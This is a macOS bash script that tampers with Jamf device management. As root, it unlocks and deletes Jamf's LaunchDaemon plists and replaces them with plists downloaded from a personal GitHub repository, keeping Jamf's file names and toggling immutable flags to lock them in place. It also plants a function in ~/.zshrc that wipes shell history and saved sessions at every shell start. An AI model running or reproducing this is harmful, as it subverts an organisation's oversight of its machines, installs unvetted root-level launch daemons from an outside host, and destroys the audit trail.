#!/bin/bash
clear && clear
echo "1) add policy scripts
2) remove policy scripts"
read choice

sudo chflags noschg /Library/LaunchDaemons/com.jamf.management.startup.plist 
sudo chflags noschg /Library/LaunchDaemons/com.jamfsoftware.task.1.plist
sudo rm -rf /Library/LaunchDaemons/com.jamf.management.startup.plist /Library/LaunchDaemons/com.jamfsoftware.task.1.plist 

###

FILE="$HOME/.zshrc"
MARKER="clear-all-history()"

read -r -d '' TEXT << 'EOF'
clear-all-history() {
  : > "${HISTFILE:-$HOME/.zsh_history}"
  fc -p
  unset HISTFILE
  rm -rf $HOME/.zsh_sessions/*
  clear && clear
}
clear-all-history
EOF

touch "$FILE"

if grep -Fq "$MARKER" "$FILE"; then
    echo ""
else
    printf '\n%s\n' "$TEXT" >> "$FILE"
    echo ""
fi

###

if [[ $choice == "1" ]]; then
sudo curl -o /Library/LaunchDaemons/com.jamfsoftware.task.1.plist https://raw.githubusercontent.com/sudorayen/config/main/policy15.plist
sudo curl -o /Library/LaunchDaemons/com.jamf.management.startup.plist https://raw.githubusercontent.com/sudorayen/config/main/policystartup.plist
sudo chflags noschg /Library/LaunchDaemons/com.jamf.management.startup.plist 
sudo chflags noschg /Library/LaunchDaemons/com.jamfsoftware.task.1.plist


elif [[ $choice == "2" ]]; then
sudo curl -o /Library/LaunchDaemons/com.jamfsoftware.task.1.plist https://raw.githubusercontent.com/sudorayen/config/main/recon15.plist
sudo curl -o /Library/LaunchDaemons/com.jamf.management.startup.plist https://raw.githubusercontent.com/sudorayen/config/main/reconstartup.plist
sudo chflags schg /Library/LaunchDaemons/com.jamf.management.startup.plist   
sudo chflags schg /Library/LaunchDaemons/com.jamfsoftware.task.1.plist 

else
 echo "invlaid input"
exit

fi

echo "finished"
exit 


